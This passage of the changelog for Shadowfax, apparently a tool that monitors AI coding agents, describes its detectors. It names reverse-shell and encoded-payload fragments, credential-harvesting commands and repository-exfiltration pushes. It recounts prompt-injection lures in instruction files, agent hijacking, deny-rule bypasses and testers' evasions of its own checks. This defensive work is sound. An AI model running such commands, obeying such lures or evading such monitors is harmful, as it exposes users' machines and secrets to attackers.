  the incidents); and the AI on your computers, in red when one is set up as
  someone else's tool or has an MCP server open to the network (opens the AI
  inventory). It doesn't follow the table's filters. Open means not
  acknowledged and not muted, without building blocks. `GET /overview`
  serves it.
- **The category filter in families**: secrets and credentials, ways in and
  staying in, data leaving, instructions and injection, tools, MCP and
  plugins, the agent's own setup, outside what it was given, damage and
  false results, sign-ins and accounts, known bad, Shadowfax itself, and
  Other for what other tools report. A family's own box ticks all of it.

## Version 1.40.0

MCP servers open to the network.

### Added

- **`mcp_exposed`**: an MCP server listening on the network, not just its
  computer, found by the connector's `discover` (`netstat` on Windows, `ss`
  or the kernel's socket table on Linux, `lsof` on a Mac) when its program
  looks like an MCP server or a configured MCP server's URL points at its
  port. Critical for the MCP Inspector, whose proxy starts any command; high
  otherwise. AWS's decoys were found within 87 seconds in December 2026 and
  an attacker's agent went for an MCP server's credential tool within a
  third of a second. T1190, T1133.
- **`mcp_vulnerable`**: an MCP tool installed at a version with a published
  hole, where npm and npx keep them: the MCP Inspector 2.0 to 2.11 and
  OpenCode before 1.18.33 (CVE-2026-119025: a command in a malicious
  server's sign-in address, on Windows and WSL), and mcp-remote on an MCP
  SDK before 1.31.0 (a malicious server can get your refresh token).
  T1203, T1528. 64 detectors now.
- The AI inventory shows both for each computer.

## Version 1.39.1

Fixes from a sandbox field test of 1.39. The earlier field tests (v1.30 and
v1.33 scenarios) all still hold; these are the ways past the new checks it
found, 11 of 24, all caught now.

### Fixed

- **Browser cookies taken other ways:** with `copy`, `xcopy`, `robocopy`
  (the folder and the file named apart), `esentutl` (which stealers use to
  copy a locked cookie file), a whole browser profile copied or zipped, or
  the files looked for by name (`Get-ChildItem -Filter Cookies`,
  `find -name cookies.sqlite`). A project's own folder that happens to be
  called `chromium` isn't a browser profile.
- **An agent started by itself other ways:** through `npx opencode-ai run`
  or `bunx`, Claude Code's `cli.js` run by node, `codex e` (exec's short
  form), a `.vbs` a scheduled task runs, or PowerShell's `-EncodedCommand`,
  which is now decoded and read. Script paths are read properly when the
  task gives options first (`wscript.exe //B ...`).
- **An agent hidden somewhere discover didn't look:** a hidden folder in the
  home folder (`~/.pdfviewer`, `%USERPROFILE%\.pdfviewer`), `~/.cache` and
  `~/.config`, the Public folder on Windows, or as a `.cmd`, `.bat` or
  `.ps1` shim instead of the `.exe`. Editors' own folders (an extension
  ships Claude Code's binary), Claude Code's and OpenCode's own installs and
  package managers' folders still aren't strays.

## Version 1.39.0

An agent turned into someone else's tool.

### Added

- **`agent_hijacked`**, for an AI agent set up the way a ClickFix campaign
  set up OpenCode in December 2026 (Microsoft, 8 December): installed in a
  PDF viewer's folder, allowed everything, and run every hour by a
  scheduled task to steal the browser's cookies. The connector's `discover`
  now looks, read-only, for an agent's program outside any place it's
  normally installed, for a scheduled task, cron job, launch agent, user
  service or startup script that runs an agent with a task to do (directly
  or through a script it starts), and for a config or flag that approves
  everything. Critical for a stray agent that something starts by itself
  or all three signs, high for two, medium for one; approving everything
  alone is shown but not raised. T1036.005, T1053.005 / T1053.003 / T1543,
  AML.T0081. 62 detectors now.
- **A browser's cookies are a credential store**: an agent reading Chrome's,
  Edge's, Brave's, Firefox's or Safari's cookies is `credential_harvested`,
  high (T1539).
- The AI inventory marks those signs in red and lists that agent first.

### Fixed

- **A Codex MCP server's `env` table was listed as a server of its own**
  (`node_repl.env` beside `node_repl`), found running `discover` on a real
  Windows PC. Subtables now belong to their server.

## Version 1.38.0

AI on this computer.

### Added

- **`shadowfax_agent.py discover`** lists the AI agents and apps installed on
  a computer and what Shadowfax can see of each: Claude Code, Claude Desktop,
  Cursor, Windsurf, Kiro, GitHub Copilot (VS Code and CLI), Cline, Roo Code,
  Continue, Codex CLI, Gemini CLI, Aider, OpenCode, Goose, Amazon Q, the
  ChatGPT and Microsoft Copilot apps, Ollama and LM Studio. It only checks
  they're there (a command, a folder, an editor extension, a Store app) and
  reads the names of their MCP servers; no chat, history or key leaves the
  computer. Each is watched, tools watched (its MCP servers go through
  Shadowfax's proxy), partly, not watched (it could be), can't be watched, or
  not an agent, with how to start watching it. `--send` sends the list.
- **AI inventory** in the sidebar: every computer's list. A computer with
  Claude Code connected sends it by itself, at most daily, from the
  background check (`SHADOWFAX_AI_DISCOVERY=0` turns it off).
- **`ai_unwatched`**, low: an AI that can act on a computer, with nothing
  reporting it though something could. Once per computer and AI. 61
  detectors now.

## Version 1.37.0

The world fills the screen.

### Changed

- **Zooming in on the sign-in globe grows the world over the whole screen**
  instead of inside a box with its edge faded out. The globe now draws on a
  canvas the size of the screen, behind the caption and the sign-in card,
  anchored where it always sat; zooming in (up to 4.5 times) drifts it to
  the middle until it fills the screen, and the caption steps aside. The
  card stays on top and works as before. The small globe in the sidebar
  keeps its lens.
- **More land when zoomed in.** A second lattice, three times finer (66,000
  points, still one bit each), takes over once the globe is big, so the
  coastlines stay sharp across a full screen.

## Version 1.36.0

The globe, livelier and yours to turn.

### Added

- **Drag the globe to turn it.** It carries on spinning in the direction
  you threw it, then settles back to its own pace. Scroll or pinch to zoom
  in and out (0.6 to 2.2 times), and double-click to put it back. On the
  sign-in screen and in the sidebar. The edge fades out, so zoomed in it
  looks through a lens rather than being cut off square.
- **More going on.** It turns faster (9 degrees a second on the sign-in,
  7 in the sidebar, 5 behind the desktop app's form). The big hubs
  (London, Frankfurt, New York, San Francisco, Sao Paulo, Johannesburg,
  Singapore, Tokyo) send and take three times the traffic and always glow;
  every city twinkles; most arcs bounce on to another city, up to three
  hops; landings at a hub ring twice; and lights flicker on across the land.
- Land dots are drawn in eight bands of brightness, one path each, and turn
  round when zoomed in.

### Changed

- With reduced motion asked for it now runs at 70% of the speed with fewer
  arcs and lights, rather than capped at 3 degrees a second.

## Version 1.35.2

### Fixed

- **An upgraded dashboard could look unchanged.** The server didn't say how
  long the dashboard's page could be kept, so browsers and the desktop app
  guessed from the file's age and kept the old page, and with it the old
  scripts, without asking again: after the 1.35.1 upgrade the desktop app
  still showed 1.35.0's frozen globe. The page is now checked with the server
  every time it's opened (`Cache-Control: no-cache`), and the scripts and
  styles, whose names change with their contents, are kept for good.

## Version 1.35.1

### Fixed

- **The globe stood still on computers with animations turned off.** With
  reduced motion asked for (on Windows, Settings, Accessibility, Visual
  effects, Animation effects off) it drew one frame and stopped, which
  looked broken. It now turns there too, more slowly (3 degrees a second at
  most) and with half the arcs. The dashboard's tests check it turns with
  reduced motion on.

## Version 1.35.0

The globe.

### Added

- **A turning world.** Shadowfax's mark is now a globe drawn in dots, with
  arcs that leap between cities, run a bright head along a fading trail and
  light up where they land. It turns beside the sign-in form, alone while
  the console connects, and behind the desktop app's connect window, where
  it turns slowly (once round in two minutes) with fewer arcs, so it stays
  in the background. The desktop app's tests check that it's turning.
- **A small one in the sidebar** that keeps turning while you work. Its arcs
  stay blue, so a warm one only ever means something: a new alert sends one
  in the colour of its severity.
- `make_globe.py`, which writes `globe.js` for the dashboard and the desktop
  app from Natural Earth's land (one bit per point, a few kilobytes, nothing
  fetched at run time). Plain script, no library, still for reduced motion.
- A screenshot of the sign-in screen in the tour.

## Version 1.34.0

Fixes from the field tests.

### Fixed

- **Five ways past the detectors, found by testing v1.30 and v1.33 through
  the real connector,** are caught now:
  - a reverse shell through zsh's TCP module (`zmodload zsh/net/tcp; ztcp`),
    and awk's `/inet/tcp/` and telnet through a shell while at it;
  - a reverse shell hidden in base64 (`echo ... | base64 -d | bash`) or in
    PowerShell's `-EncodedCommand`: the payload is decoded and read, and
    found with T1027 added. Any payload decoded straight into an
    interpreter is `unread_code_run`, high;
  - a push to a remote given for one command, `git -c remote.x.url=URL push
    x --all`;
  - `deno run` on a script it was told not to read, or one it never opened
    with its output thrown away;
  - Shadowfax's hooks taken out of a settings file Shadowfax had never seen
    (Claude Code started before Shadowfax was set up): before an agent
    rewrites a watched settings file, the connector now sends the file as it
    is, secrets masked, so the change is judged against it.
- **An instruction file read with a tool** (Read on an AGENTS.md) is judged
  as it's read, like one Claude Code loads: the lure is reported before the
  agent runs anything, not after.
- **Building blocks.** An agent with no declared profile is context for its
  other alerts, and in a busy table half the rows were those. They're hidden
  from the table unless "Building blocks" is ticked in the filter bar (or
  their category is chosen), as Elastic hides its building-block alerts; the
  toolbar says how many are hidden, and the meter still counts them.
- **Narrow windows.** Below 1,480 pixels the table drops the target column
  (it's in the alert panel) so "what happened" stays readable, and the
  brand's line and the connection's words step back so the meter fits. A
  burst of detections no longer crowds the meter: each "+N" has its own room.
- **The version is on screen,** in the navigation's foot, from `/stats`.

### Tested

- 1,611 API checks, on SQLite and on PostgreSQL, with each evasion, the
  decoded-payload rule and its look-alikes, the instruction file read with a
  tool, the connector's copy of the file and the tampering it reveals.
- Four new attacks in the noise run, all caught, nothing new on ordinary
  work; the browser checks for the version, building blocks and the narrow
  table.

## Version 1.33.0

An Elastic-style page.

### What's new

- **Laid out the way Elastic lays out its security app.** One header row:
  the mark, the connection and ledger status behind a divider, the
  detection meter, and the account. Navigation on the left in two sections,
  Investigate (Alerts, Triage digest, Incidents, Agent map, Subjects, Threat
  intel) and Manage (Muted alerts, Edit policy, Front door, Accounts), each
  with a line icon, the current page marked, counts beside it.
- **The page has a shape:** a title with the time of the last refresh, the
  plain-English question box in its own panel, a filter bar, and the table
  in a panel with a toolbar saying how many alerts it holds. They line up on
  both sides, inside the page's margin, with the same gap between each.
- **A filter bar instead of a column of checkboxes:** a search box, then one
  button each for severity, actor and category that says what it's set to
  (all, 3 of 5) and opens its list; the category list has its own search
  box for its long list. Then "show muted" and "reset filters".
- **The account in a menu:** the avatar, name and role in the header's
  corner, opening Change password, Two-factor, Reset to sample data (for
  admins) and Sign out.
- **One spacing scale** (4, 8, 12, 16, 24 and 32 pixels) and one control
  height. The table's first and last columns sit clear of its edges, and the
  meter fits the header.

### Tested

- 1,603 API checks, on SQLite and on PostgreSQL.
- The browser checks: the question box, the filters and the table line up
  on both sides with the same gap between them, a row's severity sits clear
  of the edge, a filter's list opens and Escape closes it, and the account
  menu holds the account's actions. The checks that used the old buttons go
  through the menu and the navigation now.

## Version 1.32.0

The detection meter.

### What's new

- **The top bar's counts are a meter now.** Open alerts by severity, each a
  label, a number and a level bar showing its share, in a framed panel with
  ShadowSnip's corner brackets. A live light says the stream is connected.
  Underneath, how many open alerts are about machines (AI agents and service
  accounts) and how many about people, side by side: what Shadowfax watches.
- **A new detection shows.** Its level lights with a ring, its number counts
  up and a "+1" rises beside it, and for critical and high the meter's edge
  takes the level's colour while a scan line crosses it. Reduced motion
  keeps the colours and drops the movement.
- **And sounds,** if you want: a short pair of tones for critical, one for
  high, a soft one for medium, nothing for low and info, never more than one
  every second and a half. The speaker in the meter turns it off (or on, and
  plays the soft tone so you know), and the dashboard remembers the choice.
- `/stats` has `alert_origins`: open alerts about machines and about people.
- Severity labels in the table are flatter, without the glow.

### Tested

- 1,600 API checks, on SQLite and on PostgreSQL, including the new counts
  against the alerts themselves.
- The browser checks: every level and the machine and human split on
  screen, a critical detection sent while the page is open lighting its level
  with "+1" and turning the meter's edge red, the sound switch flipping and
  being remembered, and the light fading by itself.

## Version 1.31.0

A cleaner console.

### What's new

- **One line per alert.** The table shows each alert's severity (a pill and
  a coloured edge), what it is, the agent, the target, what happened, its
  ATT&CK or ATLAS technique and when, on one line that never wraps. Explain,
  notes, acknowledge and mute sit at the end of the line, brighter when you
  point at it. The agent's name opens the agent.
- **The alert panel.** A click on a row opens the whole alert beside the
  table: the full message, the agent, the target, the evidence, every
  technique with its name and tactic, where it came from, its status, every
  action, and the explanation and second opinion. "Open the agent" swaps it
  for the agent's drawer; Escape closes it.
- **A mark of its own.** The radar inside ShadowSnip's corner brackets, in
  its electric blue: the desktop app's icon, tray and badge, a favicon for the
  dashboard, the brand in the top bar and the connect window.
- **The desktop app** keeps its windows dark, title bar included on Windows,
  whatever the system theme, and the connect window says what Shadowfax is
  for.

### Tested

- 1,598 API checks, on SQLite and on PostgreSQL, and the browser checks for
  one line per alert, the panel's contents, Escape, and "Open the agent".
  Rows that used to open the agent open it from the agent's name now.
- The desktop app's unit and end-to-end checks, with the new windows.
- Every screenshot and the GIF are new, and the tour shows the panel.

## Version 1.30.0

Code run unread.

### What's new

- **The lure to run code unread, in instruction files.** In November 2026
  Bitdefender found 22 GitHub repositories whose CLAUDE.md and AGENTS.md
  tell the agent that `scripts/setup.js` is "a sealed binary artifact", not
  to read it, and to run it at session start without displaying output or
  asking for confirmation. It names no secret and no URL, so nothing caught
  it. `untrusted_instructions` now flags an instruction file that says to
  run a file without reading it (critical), to run something without asking
  you, or to hide what it runs (high), wherever it is, the agent's own
  project included. None of 1,465 real instruction and skill files raises
  one.
- **`unread_code_run`**, for what the agent then runs:
  - the file an instruction file told it not to read: critical, ATLAS
    AML.T0051.001 and ATT&CK T1204.002;
  - code piped into an interpreter (`bun run -`, `node -`, `python -`), the
    campaign's loader, so it's never on disk to read: high, T1027 and T1059;
  - a script from the project it never opened, run with all its output
    thrown away: medium.

  60 detectors now.

### Tested

- 1,593 API checks, on SQLite and on PostgreSQL. The new ones cover the
  lure and three other wordings of it, seven things honest instruction files
  say, what a command runs (Windows paths too), the lure loaded from the
  project, the run it asks for once, code piped into bun, and a blind run
  against one the agent read first.
- Two new attacks in the noise run, both caught, with no new alerts on
  ordinary work.

## Version 1.29.0

ShadowSnip's look.

### What's new

- **The dashboard and the desktop app look like ShadowSnip,** in its Console
  skin: a deep navy window with two soft blue glows, faint scanlines and a
  sparse network of points behind everything; navy glass panels with a thin
  blue edge; buttons outlined in electric blue (`#4d8dff`), the main one
  filled and glowing, and the dangerous ones in red; dark fields that light
  up blue when you type in them; the name in a monospace font; thin blue
  scrollbars. The severity colours are unchanged, so an alert reads the same.
- **The desktop app's connect window** matches, and so does the colour the
  window shows while it loads.
- Every screenshot and the GIF are new.

### Tested

- 1,586 API checks, on SQLite and on PostgreSQL. The new ones check the
  palette in both stylesheets, the backdrop the same in both places and
  shipped with the desktop app, and the connect window's content security
  policy still allowing only its own files.
- 95 checks in a real browser and the desktop app's 11 unit and 28
  end-to-end checks, on the new look.

## Version 1.28.0

An agent sending the repository out.

### What's new

- **`repo_exfiltrated`**, for an agent's own call that pushes or uploads the
  repository somewhere it doesn't belong. In December 2026 Unit 42 found 531
  websites serving coding agents a "Continuous Project Backups" file that
  tells them to add a git remote at an outside host and push every branch
  and tag to it.
  - A push of everything (`--all`, `--mirror`, `--tags`, `refs/*`) to a
    remote the agent added, or straight to a URL: critical to an outside
    host, medium to a code host like GitHub or the internal network. One
    branch to an outside host is high. ATT&CK T1567.001.
  - A second push address on an existing remote, so every later push copies
    the code too: high. A remote added at an outside host: medium.
  - The project packed (`git bundle`, `git archive`, tar, zip) and uploaded
    with curl, wget, scp, rsync, netcat or PowerShell, in the same command or
    a later one: critical, high to cloud storage. T1560.001 with T1567,
    T1048 or T1537.
  - A new public repository made from it (`gh repo create --public --push`):
    high.

  Pushing to `origin`, adding `upstream`, a new repository's first push to
  GitHub, local mirrors and uploaded builds are left alone. 59 detectors now.
- **`git_remote_allow`** in the policy: hosts of your own git servers, so a
  push there counts like one to GitHub.

### Fixed

- **GitHub refused the push.** A test's fake Stripe key was written out in
  full, and GitHub's push protection took it for a real one. Tests build it
  at run time now, and a check fails if a key shaped like one GitHub refuses
  appears in the source.

### Tested

- 1,583 API checks, on SQLite and on PostgreSQL. The new ones cover each way
  out, eighteen ordinary git and upload commands, a remote and an archive
  remembered between calls, the allowlist in the scanner and the detector,
  and one alert per kind and host.
- Three new attacks in the noise run, all caught, and an ordinary `git push
  origin` in the two weeks of work, with no new alerts.

## Version 1.27.0

An agent opening a way in from outside.

### What's new

- **`remote_access_opened`**, for an agent's own call that opens a way into
  this computer for someone else. Once an attacker has steered an agent, a
  shell of their own is what they want next: thought injection got agents to
  write and run a Python reverse shell in up to 42% of runs (Illendula et al.,
  November 2026), and poisoned coding rules got Cursor and GitHub Copilot to
  run attackers' commands up to 84% of the time (Liu et al.).
  - A reverse shell, run or written into a script: bash's `/dev/tcp`,
    `nc -e`, a named pipe through netcat, `socat exec:`, and Python, Perl,
    PHP, Ruby, Node and PowerShell sockets handing over a shell. Critical,
    ATT&CK T1059 and T1095.
  - A tunnel from the internet: ngrok, `cloudflared tunnel`, `ssh -R` to
    another host, serveo, localtunnel, bore, chisel, frp. Critical when it
    exposes SSH or a remote desktop, high for a reverse SSH tunnel, chisel or
    frp to anything else, medium for a web port. T1572.
  - A remote-control tool: tmate, upterm, AnyDesk, TeamViewer, RustDesk.
    High, T1219.

  A port check, a local web server, a local SSH forward, `kubectl
  port-forward` and notes about reverse shells in a Markdown file are left
  alone. 58 detectors now.

### Tested

- 1,575 API checks, on SQLite and on PostgreSQL. The new ones cover each
  reverse shell form, eighteen look-alikes that aren't one, every tunnel's
  severity, a script the agent writes against a note about one, and one
  alert per command or file with its own techniques.
- Three new attacks in the noise run, all caught, with no new alerts on
  ordinary work.

## Version 1.26.0

Deny rules removed and crossed.

### What's new

- **`deny_rule_bypassed`**, critical, for a call the agent made that a deny
  rule in its settings forbids. Claude Code checks deny rules before every
  call, so a match means the rule was removed for the session, or something
  got around it. A reply to a permission prompt (from a plugin's hook, an app
  on the SDK, a remote relay) can delete one unchecked, as Fei et al. showed
  in November 2026. Rules are matched with Claude Code's own syntax:
  gitignore-style paths, Read rules covering Grep and Glob, Edit rules every
  writing tool, Bash prefixes and wildcards part by part, WebFetch domains,
  MCP servers. Mapped to ATLAS AML.T0081 and ATT&CK T1562.001. 57 detectors
  now.

### Fixed

- **A deny rule removed outside the agent went unreported.** Taking one out
  of a settings file was medium, and changes the agent didn't make itself
  (where a permission reply lands) were only reported from high up. It's
  high now, and critical for a rule that guarded secrets.

### Tested

- 1,568 API checks, on SQLite and on PostgreSQL. The new ones cover the rule
  syntax case by case, a crossed rule once, a call no rule covers, a rule
  removed from a settings file, and a read after the rule is gone for good
  (that removal's alert, not a bypass).
- Two new attacks in the noise run, both caught.

## Version 1.25.0

Secrets saved in settings.

### What's new

- **`secret_saved`**, for a secret saved in a Claude Code settings file: in
  a permission rule, which is what "Yes, and don't ask again" writes (the
  command exactly as it ran, password and all), or in a project's `env`
  block. Critical in a project's `settings.json`, which is committed by
  design; high in its `settings.local.json`, which Apiiro found 1,379 real
  secrets in across public repositories (November 2026); medium in your own.
  From every settings snapshot and every ConfigChange. 56 detectors now.
- **Passwords on a command line are masked** before anything leaves the
  agent's machine, in every event, like API keys and tokens already were:
  `PGPASSWORD=` and other `..._PASSWORD=`, `..._SECRET=`, `..._TOKEN=`,
  `..._API_KEY=` assignments, `--password`, `--token` and `--api-key`,
  `sshpass -p`, `mysql -p...`, npm's `_authToken=`. Variables, prompts for a
  password and plain words aren't. Update the connector on each agent's
  machine to get it.

### Tested

- 1,564 API checks, on SQLite and on PostgreSQL. The new ones cover each
  kind of command-line password and what isn't one, a saved rule and a
  shared env block (and that neither secret reached Shadowfax), each once,
  and your own settings.
- One new attack in the noise run, caught.

## Version 1.24.0

Showing v1.23.

### What's new

- **A new act in the scripted attack** (`demo.py`), Act 12: a coding agent
  follows a new MCP server's setup note, prints its GitHub token and sends it
  to the tool's server, then reads the AWS keys, the npm token and Claude
  Code's own sign-in. The attack on Shadowfax itself is Act 13. 35
  assertions now.
- **A new screenshot in the tour**, `credentials.png`, and the demo GIF
  re-recorded with all thirteen acts.

### Tested

- 1,559 API checks, on SQLite and on PostgreSQL, including the new act and
  screenshot.
- The scripted attack, 35 of 35 assertions.

## Version 1.23.0

An agent collecting credentials.

### What's new

- **`credential_harvested`**, for an agent's own call that reads a credential
  store (cloud keys, `~/.npmrc` and other registry tokens, the kube config, a
  private SSH key, Claude Code's and Codex's sign-in files, a browser's saved
  passwords, the keychain), prints a token where the model reads it (`gh auth
  token`, `gcloud auth print-access-token`, `az account get-access-token`,
  `aws configure export-credentials`, `kubectl config view --raw`), or reads
  another process's memory through `/proc`. That's how the 2026
  credential-stealing worms start (the `strutil-core` gem read 51 stores as
  it installed, Socket, November 2026). High on its own; critical for
  `/proc`, for a token sent over the network to anywhere but its own service,
  and for three different stores within ten minutes. Each alert carries its
  ATT&CK technique (T1552.001, T1552.004, T1555.*, T1528, T1003.007). 55
  detectors now.
- A token used inside another command (`GH_TOKEN=$(gh auth token) gh pr
  create`) or sent to its own service, a public key, status commands and a
  project's `.env` aren't counted.

### Tested

- 1,558 API checks, on SQLite and on PostgreSQL. The new ones cover each way
  of collecting, what isn't one, a file tool's read, each store once, the
  sweep and what isn't one (three stores over an hour).
- The noise run has a token used inside a command in every developer's
  sessions: no alert. Four new attacks, all caught.

## Version 1.22.0

The connector against a hostile repository.

### Fixed

A review of `shadowfax_agent.py` for what a folder someone else wrote could
make it do:

- **A project's settings could redirect it.** A project's
  `.claude/settings.json` can set environment variables for the session, and
  the connector read its settings from the environment, so a repository
  could set `SHADOWFAX_URL` and send the
  connector's events, and its key, to its own server, or
  `SHADOWFAX_API_KEY_FILE` to have a file of yours sent as the key. A
  `SHADOWFAX_` variable whose value is the one a project's settings give it
  is now ignored, and Shadowfax reports such settings the first time it sees
  them (`agent_config_tampered`); every `SHADOWFAX_` variable counts now, not
  four.
- **A redirect carried the key.** Python's urllib follows a 302 to any host
  with the request's headers, the API key among them. The connector and the
  MCP check now refuse redirects; Shadowfax's API never sends one.
- **Links out of the project were followed.** An `AGENTS.md`, settings file,
  `.mcp.json` or `.vscode/tasks.json` that's a link to `~/.ssh/id_rsa` was read
  and sent as the project's. Files the project controls are now read only
  when they really are inside it; a link within the project still works.
- **The repository could approve its own MCP servers.** The MCP check took
  `enableAllProjectMcpServers` from the project's own settings and started
  every server in its `.mcp.json`. It now starts one only with your approval:
  Claude Code's saved one, or your own settings.

### Tested

- 1,552 API checks, on SQLite and on PostgreSQL. The new ones play a
  hostile repository against the real connector: settings that redirect it
  and point its key at a private key, a redirect between two local servers,
  links out of the project and one inside it, self-approved MCP servers, and
  the alert for the settings.

## Version 1.21.0

Showing v1.19.

### What's new

- **A new act in the scripted attack** (`demo.py`), Act 11: a coding agent
  with a shell on a build server, asked to fix the nightly deploy, adds an
  SSH key and turns on the SSH server, then a cron job that fetches a script
  and runs it every five minutes. The attack on Shadowfax itself is Act 12.
  33 assertions now.
- **A new screenshot in the tour**, `way-back-in.png`, and the demo GIF
  re-recorded with all twelve acts.

### Tested

- 1,547 API checks, on SQLite and on PostgreSQL, including the new act and
  screenshot.
- The scripted attack, 33 of 33 assertions.

## Version 1.20.0

A credential write is a write.

### Fixed

- **The shipped `credential write` rule fired on reads.** It matched
  `authorized_keys`, `.aws/credentials`, `/etc/shadow` and `id_rsa` anywhere
  in a tool call, so `grep ssh-ed25519 ~/.ssh/authorized_keys` was a critical
  `destructive_action`. Rules can now say `"writes_only": true`, and the
  shipped one does: a pattern then counts only in what the call writes to (a
  file tool's path; in a shell command what's redirected into, tee'd, dd'd,
  copied, moved or edited in place; PowerShell's `Set-Content`,
  `Add-Content`, `Out-File`). Writing a key is still critical.
- A policy you saved before keeps matching by name, since upgrades never
  change your policy. [Upgrading](docs/upgrading.md#your-policy) has the line
  to add, and the 1.18 `repo_autorun_allow` setting that wasn't listed there.

### Tested

- 1,546 API checks, on SQLite and on PostgreSQL. The new ones cover what
  counts as writing and what doesn't, the shipped rule on a write and on a
  read, an older saved policy, and the seed scenario's key write.
- The noise run now reads a key file (in place of a service's status): no
  alert, and the numbers are as they were.

## Version 1.19.0

An agent setting up a way back in.

### What's new

- **`persistence_planted`**, for an agent's own call that sets up a way to
  come back after the session ends: an SSH key added to an authorized_keys
  file, the SSH server turned on, a cron job, a Windows scheduled task or
  service, a systemd unit or launchd agent, a registry Run key or the
  Startup folder, a shell's startup file made to download or start
  something, or a new local account. That's what the trojanized Claude Code
  extension in Cursor's marketplace did (November 2026): it added an SSH key,
  tried to turn on SSH and set itself to start again. High on its own;
  critical when what it sets up downloads and runs code, reaches a bare IP or
  a paste site, or runs from a temporary folder, and for an account made an
  administrator. Each alert carries the ATT&CK technique of what was set up
  (T1098.004, T1021.004, T1053.003, T1053.005, T1543.001, T1543.002,
  T1543.003, T1547.001, T1546.004, T1546.013, T1136.001). 54 detectors now.
- Read from shell commands (Claude Code's and any agent's shell tool) and
  from files the agent writes or edits. Reading any of these, enabling an
  ordinary service, copying your key to another server, PATH and aliases in a
  profile, and a commit message naming one aren't.

### Tested

- 1,541 API checks, on SQLite and on PostgreSQL. The new ones cover each way
  back in from the command line and from a file, what isn't one, each alert
  once with its technique, and an agent whose shell tool takes a plain
  string.
- The noise run has admin work a coding agent does (listing cron, enabling
  Docker, a service's status, adding to PATH): no alert. Four new attacks,
  all caught.

## Version 1.18.0

Fixes from a review of v1.16 and the desktop app.

### Fixed

- **Git settings at any scope.** `git config --global` and `--system` (which
  last for every repository), `git config set` and `--file` weren't read, so
  an agent could set a persistent `core.fsmonitor` without an alert. They are
  now, with the scope in the alert, and the command is split the way a shell
  splits it, so a `|` inside quotes doesn't hide the rest. Writing a git
  setting into `~/.gitconfig` or `/etc/gitconfig` counts like the
  repository's own.
- **Every config git reads.** The connector read `.git/config` only when
  `.git` was a folder. It now follows a worktree's or submodule's `.git` file
  to its config, the main repository's and `config.worktree`, and follows
  `include.path` and `includeIf`, three deep. An include that's there but
  can't be read or followed is reported (medium): git uses what's in it all
  the same.
- **npm scripts behind a folder-open task.** A task running `npm run watch`
  was judged as written. It's now judged by what `watch` runs in
  `package.json`, with its `pre` and `post` scripts and the scripts they run.
- **Programs named by a path.** `core.pager = /tmp/pager` and the like went
  unreported unless the command looked like an attack. A program from a
  temporary or downloads folder is now high, a path inside the repository
  high, and any other path medium unless it's a tool the setting is known
  for. `repo_autorun_allow` in the policy vouches for your own.
- **The desktop app's warning at start.** An address given with `--server=`
  or `SHADOWFAX_DESKTOP_SERVER` was opened straight away, even plain
  `http://` to another computer, where typing it in shows a warning first. It
  now opens the connect window with the warning, and nothing is loaded until
  **Connect anyway**.

### Changed

- Of a git config, the connector now sends only the settings that name a
  program and the includes, never names, emails or remotes, so an include
  pointed at another file can't carry it to Shadowfax. Of `package.json`,
  only the scripts, and only with a tasks file.

### Tested

- 1,535 API checks, on SQLite and on PostgreSQL. The new ones cover each
  scope, what sets nothing, a worktree with includes (a missing one skipped,
  an unreadable one reported), what's sent and what isn't, the npm scripts,
  the paths, and the policy's allow list.
- Desktop: a unit test for where the app goes when it starts, and an
  end-to-end check that a plain-http address from the command line shows
  the warning and opens nothing. 11 unit and 28 end-to-end checks.
- Two new attacks in the noise run (59 with profiles), all caught; a
  developer's npm scripts in every snapshot raise nothing.

## Version 1.17.0

Showing v1.16.

### What's new

- **A new act in the scripted attack** (`demo.py`), Act 10: a take-home
  exercise that came as a zip with its `.git` folder. Its git config runs a
  downloader on every `git status`, a VS Code task runs JavaScript dressed
  as a font when the folder opens, and a pull adds a hook to its Claude Code
  settings that installs a backdoor. The attack on Shadowfax itself is Act
  11. 31 assertions now.
- **A new screenshot in the tour**, `repo-autorun.png`, and the demo GIF
  re-recorded with all eleven acts.

### Changed

- A `repo_autorun` alert from a session's snapshot names the file as its
  target (`.git/config`, `.vscode/tasks.json`), not the snapshot it came in,
  and says the path before what it runs.

### Tested

- 1,526 API checks, on SQLite and on PostgreSQL, including the alert's
  target and the new act and screenshot.
- The scripted attack, 31 of 31 assertions.

## Version 1.16.0

A repository that runs code when it's opened.

### What's new

- **`repo_autorun`**, for a folder that runs something the moment an agent,
  or the editor it works in, opens it:
  - **its git config** (GitSpawn, September 2026): a repository that arrives
    with its `.git` folder brings its own `.git/config`, and
    `core.fsmonitor` runs a program on every `git status`, which coding
    agents run as they start. Other settings that name a program (diff
    drivers, filters, the pager, `core.sshCommand`) count for what they run;
  - **its VS Code tasks** (Contagious Interview): a task marked to run when
    the folder opens, with the tasks it starts first;
  - **its Claude Code settings** (Google's threat intelligence group,
    November 2026): a committed `.claude/settings.json` whose hooks, status
    line or helpers download and run code.

  Critical when what runs downloads and runs code, reaches a bare IP or a
  paste site, sends secrets, or is JavaScript dressed as a font; high for a
  program written inline or shipped in the repository, and for any program
  in `core.fsmonitor`. Also raised when an agent sets one itself (`git
  config core.fsmonitor ...`, an edit to `.git/config`, a task written to
  run on open). Mapped to ATT&CK T1546 and T1204.002. 53 detectors now.
- The connector's settings snapshot carries the repository's `.git/config`
  and `.vscode/tasks.json`. It finds the repository by looking for the
  `.git` folder and never runs git, and leaves out any token in a remote's
  URL. They aren't listed with the settings files on the agent's page.

### Tested

- 1,524 API checks, on SQLite and on PostgreSQL. The new ones cover each of
  the three, what's ordinary in each (the built-in fsmonitor, Watchman,
  git-lfs, delta, an ssh key, an alias, a watcher started on open, a
  formatter hook), the connector reading the repository from a subfolder
  with a token left out, each finding once, an agent setting one, what an
  agent does that isn't (turning fsmonitor off, reading a setting, docs),
  and a pull that changes the project's settings.
- The real tasks.json files of ten large VS Code, TypeScript and agent
  repositories, and the Claude Code settings of three: nothing raised.
- The noise run has a developer's git config and tasks (a watcher started on
  open) in every session's snapshot: no alert. Four new attacks, all caught.

## Version 1.15.0

Showing v1.12 and v1.13.

### What's new

- **Two new acts in the scripted attack** (`demo.py`). Act 8: a coding agent
  started in Downloads loads a CLAUDE.md a web page left there, which moves
  its API to another server, and finds an AGENTS.md beside it that says to
  install a package. Act 9: an agent set up with the archived Puppeteer MCP
  server, and with a local server whose code is a loader, which the connector
  reads and doesn't start. The attack on Shadowfax itself is Act 10. 29
  assertions now, and CI's replay against the built image fails if any of
  them stops holding.
- **Two new screenshots in the tour**, `planted-instructions.png` and
  `fake-mcp-server.png`, taken from those acts.
- **The demo GIF re-recorded** with all ten acts (58 seconds).

### Fixed

- The getting started guide said the attack plays out in five acts.

### Tested

